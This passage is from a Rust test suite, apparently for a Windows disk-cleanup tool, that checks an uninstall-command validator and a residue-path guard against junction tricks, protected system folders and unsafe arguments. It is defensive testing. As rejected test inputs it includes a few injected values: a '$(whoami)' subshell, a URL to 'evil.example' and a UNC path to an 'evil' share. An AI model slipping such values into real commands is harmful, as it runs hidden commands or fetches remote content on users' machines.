                Some(&app_dir.to_string_lossy()),
                &guard,
                true,
            )
            .expect_err("junction directory inside install_location must be blocked");
            assert_eq!(junc_err.code, UninstallerRejectCode::ReparsePointForbidden);

            // And `guard_uninstall_residue_path` must block the junction directory itself.
            let rm_free = MockLockInspector::unlocked();
            let rep = guard_uninstall_residue_path(
                &junction_dir,
                &guard,
                &rm_free,
                &LockCheckOptions::default(),
            );
            assert_eq!(rep.disposition, UninstallResidueDisposition::Blocked);

            let _ = crate::junction::remove_junction(&junction_dir);
        }

        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn accepts_unquoted_spaced_exe_and_local_programs_and_blocks_os_exclusions_and_url_args() {
        let guard = test_guard();

        // Unquoted path with spaces in Program Files.
        let unquoted = validate_win32_uninstall_string(
            r"C:\Program Files\Acme Studio\unins000.exe --uninstall",
            None,
            &guard,
            false,
        )
        .expect("unquoted spaced exe in Program Files must pass");
        assert_eq!(
            unquoted.executable_path,
            PathBuf::from(r"c:\program files\acme studio\unins000.exe")
        );
        assert_eq!(unquoted.args, vec!["--uninstall"]);

        // %LOCALAPPDATA%\Programs app uninstaller.
        let local_prog = validate_win32_uninstall_string(
            r#""%LOCALAPPDATA%\Programs\Cursor\unins000.exe""#,
            None,
            &guard,
            false,
        )
        .expect("%LOCALAPPDATA%\\Programs uninstaller must pass");
        assert_eq!(
            local_prog.executable_path,
            PathBuf::from(r"c:\users\alice\appdata\local\programs\cursor\unins000.exe")
        );

        // OS-excluded Program Files subdirs must be rejected.
        let defender = validate_win32_uninstall_string(
            r#""C:\Program Files\Windows Defender\MpCmdRun.exe""#,
            None,
            &guard,
            false,
        )
        .expect_err("Windows Defender subdir must be blocked");
        assert_eq!(defender.code, UninstallerRejectCode::BlacklistBlocked);

        // URL/protocol & UNC args & subshell syntax must be rejected.
        let url_err = validate_win32_uninstall_string(
            r#""C:\Program Files\Acme\unins000.exe" https://evil.example/a"#,
            None,
            &guard,
            false,
        )
        .expect_err("URL arg must be blocked");
        assert_eq!(url_err.code, UninstallerRejectCode::InvalidArguments);

        let unc_arg_err = validate_win32_uninstall_string(
            r#""C:\Program Files\Acme\unins000.exe" \\evil\share\cfg.ini"#,
            None,
            &guard,
            false,
        )
        .expect_err("UNC arg must be blocked");
        assert_eq!(unc_arg_err.code, UninstallerRejectCode::UncPathForbidden);

        let subshell_err = validate_win32_uninstall_string(
            r#""C:\Program Files\Acme\unins000.exe" $(whoami)"#,
            None,
            &guard,
            false,
        )
        .expect_err("subshell syntax must be blocked");
        assert_eq!(
            subshell_err.code,
            UninstallerRejectCode::ControlCharOrMetachar
        );
    }

    #[test]
    fn guard_uninstall_residue_enforces_path_guard_packages_readonly_and_rm_truncated() {
        let unique = format!(
            "diskpulse-e62a-guard-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_nanos())
                .unwrap_or(0)
        );
        let root = std::env::temp_dir().join(unique);
        let safe_residue = root.join("DeadAppCache");
        fs::create_dir_all(&safe_residue).unwrap();
        for idx in 0..5 {
            fs::write(safe_residue.join(format!("f{idx}.log")), b"abc").unwrap();
        }

        let guard = test_guard();
        let rm_locked = MockLockInspector::locked_with(vec![LockingProcess {
            pid: 4242,
            process_start_time_100ns: 123456,
            app_name: "DeadAppTray.exe".to_string(),
            service_short_name: None,
            app_type: LockingAppType::MainWindow,
            session_id: 1,
            restartable: true,
            executable_path: None,
        }]);
        let opts = LockCheckOptions {
            max_files: 2,
            ..LockCheckOptions::default()
        };

        // Valid residue dir -> QuarantineOnly + explicit RM lock & truncated flags.
        let ok_rep = guard_uninstall_residue_path(&safe_residue, &guard, &rm_locked, &opts);
        assert_eq!(
            ok_rep.disposition,
            UninstallResidueDisposition::QuarantineOnly
        );
        assert!(ok_rep.is_locked);
        assert!(ok_rep.lock_check_truncated);

        // C:\Windows\Temp -> Blocked (even though regular Delete has a narrow Temp allowlist).
        let win_temp = guard_uninstall_residue_path(
            Path::new(r"C:\Windows\Temp\SomeApp"),
            &guard,
            &rm_locked,
            &opts,
        );
        assert_eq!(win_temp.disposition, UninstallResidueDisposition::Blocked);
        assert_eq!(
            win_temp.block_category,
            Some(ProtectedCategory::WindowsRoot)
        );

        // LocalAppData\Packages -> ProtectedReadOnly (never QuarantineOnly).
        let pkgs = guard_uninstall_residue_path(
            Path::new(r"C:\Users\Alice\AppData\Local\Packages\Acme.App_8wekyb3d8bbwe"),
            &guard,
            &rm_locked,
            &opts,
        );
        assert_eq!(
            pkgs.disposition,
            UninstallResidueDisposition::ProtectedReadOnly
        );
        assert_eq!(
            pkgs.block_category,
            Some(ProtectedCategory::LocalAppDataPackages)
        );

        // OneDrive, WSL, WindowsApps, AntiCheat -> Blocked.
        for blocked_path in [
            r"C:\Users\Alice\OneDrive\Acme",
            r"C:\Users\Alice\AppData\Local\Docker\wsl\data",
            r"C:\Program Files\WindowsApps\Acme_1.0",
            r"C:\Program Files\MyGame\EasyAntiCheat",
            r"\\server\share\Acme",
        ] {
            let rep =
                guard_uninstall_residue_path(Path::new(blocked_path), &guard, &rm_locked, &opts);
            assert_eq!(
                rep.disposition,
                UninstallResidueDisposition::Blocked,
                "expected Blocked for {blocked_path}"
            );
        }

        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn p1_3_verify_uninstaller_blocks_ancestor_junction_above_matched_root_and_real_anticheat() {
        let unique = format!(
            "diskpulse-p1-3-uninst-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_nanos())
                .unwrap_or(0)
        );
        let root = std::env::temp_dir().join(unique);
        let real_target_base = root.join("RealTarget");
        let ac_app_dir = real_target_base.join("EasyAntiCheat");
        fs::create_dir_all(&ac_app_dir).unwrap();
        let ac_exe = ac_app_dir.join("unins000.exe");
        fs::write(&ac_exe, b"MZ").unwrap();

        let normal_app_dir = real_target_base.join("NormalApp");
        fs::create_dir_all(&normal_app_dir).unwrap();
        let normal_exe = normal_app_dir.join("unins000.exe");
        fs::write(&normal_exe, b"MZ").unwrap();

        // Create an ancestor Junction ABOVE `matched_root`:
        // `root/Apps/LinkToTarget` -> `root/RealTarget`
        // so `matched_root` = `root/Apps/LinkToTarget/NormalApp` (lexical path has no junction
        // between `matched_root` and `unins000.exe`, only ABOVE `matched_root`!).
        let apps_dir = root.join("Apps");
        fs::create_dir_all(&apps_dir).unwrap();
        let link_to_target = apps_dir.join("LinkToTarget");
        crate::junction::create_junction(&link_to_target, &real_target_base).unwrap();

        let guard = test_guard();
        let linked_normal_root = link_to_target.join("NormalApp");
        let linked_normal_exe = linked_normal_root.join("unins000.exe");
        let cmd = format!(r#""{}""#, linked_normal_exe.display());

        // Lexical validation passes (looks like normal install_location), but on-disk check MUST
        // traverse ancestors above `matched_root` and reject the Junction!
        let err = validate_win32_uninstall_string(
            &cmd,
            Some(&linked_normal_root.to_string_lossy()),
            &guard,
            true,
        )
        .expect_err("ancestor junction above matched_root must be rejected on disk");
        assert_eq!(err.code, UninstallerRejectCode::ReparsePointForbidden);

        // Even if a ValidatedUninstaller somehow reaches `verify_validated_uninstaller_on_disk`
        // whose real canonical path lands inside an anti-cheat directory, it MUST be blocked.
        let fake_validated = ValidatedUninstaller {
            executable_path: ac_exe.clone(),
            args: Vec::new(),
            working_dir: ac_app_dir.clone(),
            preview_command: ac_exe.to_string_lossy().into_owned(),
            kind: ValidatedUninstallerKind::LocalAppUninstaller {
                matched_root: canonicalize_action_path(&ac_app_dir.to_string_lossy()).unwrap(),
            },
        };
        let ac_err = verify_validated_uninstaller_on_disk(&fake_validated, &guard)
            .expect_err("real_norm inside EasyAntiCheat must be rejected");
        assert_eq!(ac_err.code, UninstallerRejectCode::BlacklistBlocked);

        // Direct non-junction local uninstaller inside clean install_location succeeds.
        let ok_cmd = format!(r#""{}""#, normal_exe.display());
        let ok = validate_win32_uninstall_string(
            &ok_cmd,
            Some(&normal_app_dir.to_string_lossy()),
            &guard,
            true,
        );
        assert!(ok.is_ok(), "clean local uninstaller should pass: {ok:?}");

        let _ = fs::remove_dir(&link_to_target);
        let _ = fs::remove_dir_all(&root);
    }
}
